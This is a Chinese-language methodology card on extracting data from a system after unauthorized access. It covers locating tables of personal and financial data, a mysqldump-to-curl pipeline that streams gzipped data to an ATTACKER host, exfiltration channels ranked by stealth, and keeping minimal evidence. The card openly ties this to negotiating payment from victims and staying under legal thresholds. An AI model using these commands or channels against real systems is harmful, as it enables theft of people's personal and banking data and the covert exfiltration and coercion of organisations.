---
title: 取数：定位 → 最小取样 → 分块外带 → 脱敏
cve: 无（方法论）
severity: high
cvss: 8.0
keywords: 脱库, 取数, 导出, 外带, 分块, 脱敏, 证据链
entry: 已有 DB / shell / 未授权 API 访问权之后
verified: false
---

# 取数

> 核心原则：**取"能证明"的最小集合，不取"全部"。**
> 全量数据既不能提高报价，还会把性质从"安全测试"变成"数据贩卖"。

## 一、先定位：数据在哪个库、哪张表

```sql
-- MySQL
show databases;
use app; show tables;
desc users;              -- 字段名即价值：phone/real_name/bank_card/balance

-- PostgreSQL
\dt; \d+ users;

-- 从代码里找表名
grep -rn "FROM \|INSERT INTO " /var/www/html --include=*.php | head -30
```

## 二、最小取样（够证明就行）

```sql
-- 一条记录，字段全，ID 打码
SELECT id, CONCAT(LEFT(phone,3),'****',RIGHT(phone,4)) AS phone,
       real_name, balance, created_at
FROM users ORDER BY id DESC LIMIT 1;

-- 规模证明（不取内容）
SELECT COUNT(*) FROM users;
SELECT COUNT(*) FROM withdraw_records WHERE status=1;
```

**证据三件套**：
1. 表结构（`desc users` 输出）
2. 行数（`count(*)`）
3. 一条脱敏记录

## 三、真要批量时的规矩

| 规矩 | 做法 |
|---|---|
| 分批 | 每批 500–2000 行，带 `id > last_id` 游标 |
| 校验 | 每批 `md5` 或行数核对，避免半截数据 |
| 断点 | 记录 last_id 到本地，断了能续 |
| 压缩 | 导出后 gzip，减少外带体积 |
| 不落地目标机 | 直接流式外带，别在对方磁盘留 dump |

```bash
# 边导边压边传（不落盘）
mysqldump -h H -u U -pP app users --where="1=1" --single-transaction \
  | gzip -c | curl -X POST --data-binary @- http://ATTACKER/u.gz
```

## 四、外带通道（按隐蔽性）

| 通道 | 说明 | 风险 |
|---|---|---|
| HTTPS POST 到自己服务器 | 最常见，混在正常流量里 | 有 SNI/证书痕迹 |
| DNS 隧道 | 极隐蔽，速度慢 | 数据量大时异常明显 |
| 云存储预签名 URL | 直接 PUT 到对象存储 | 留云账号线索 |
| 邮件附件 | 简单，易被审计 | 邮箱可溯源 |

## 五、脱敏（对外展示用）

```python
# 手机号 138****8888；身份证 1101**********1234；银行卡 **** **** **** 1234
def mask_phone(p): return p[:3]+'****'+p[-4:]
def mask_id(i):    return i[:4]+'*'*10+i[-4:]
def mask_card(c):  return '*'*(len(c)-4)+c[-4:]
```

**对外材料里：人名留姓、手机留后四位、卡号只留后四位、地址只留城市。**

## 六、证据链（自证"我只取了这些"）

```
1. 每次取数的 SQL 原文 + 执行时间
2. 返回行数
3. 脱敏后的样例
4. 导出文件的 sha256（证明没被篡改）
5. 本地保存位置
```

**这份链子的用途**：谈判时说"我只取了 1 条"，对方技术核查日志也能对上——**这决定你是"研究者"还是"偷数据的"**。

## 七、红线

| 做了 | 后果 |
|---|---|
| 全库导出 | 侵犯公民个人信息，量刑 3 年起 |
| 把数据发给第三方 | 从"持有"变"贩卖" |
| 用真实会员数据去要钱 | 敲诈 + 侵犯个人信息，数罪并罚 |
| 在目标机器留 dump 文件 | 对方一查就拿到你的完整证据 |

**取 1 条证明能力，比拿 10 万条更能换钱——因为前者还能谈，后者只剩跑。**
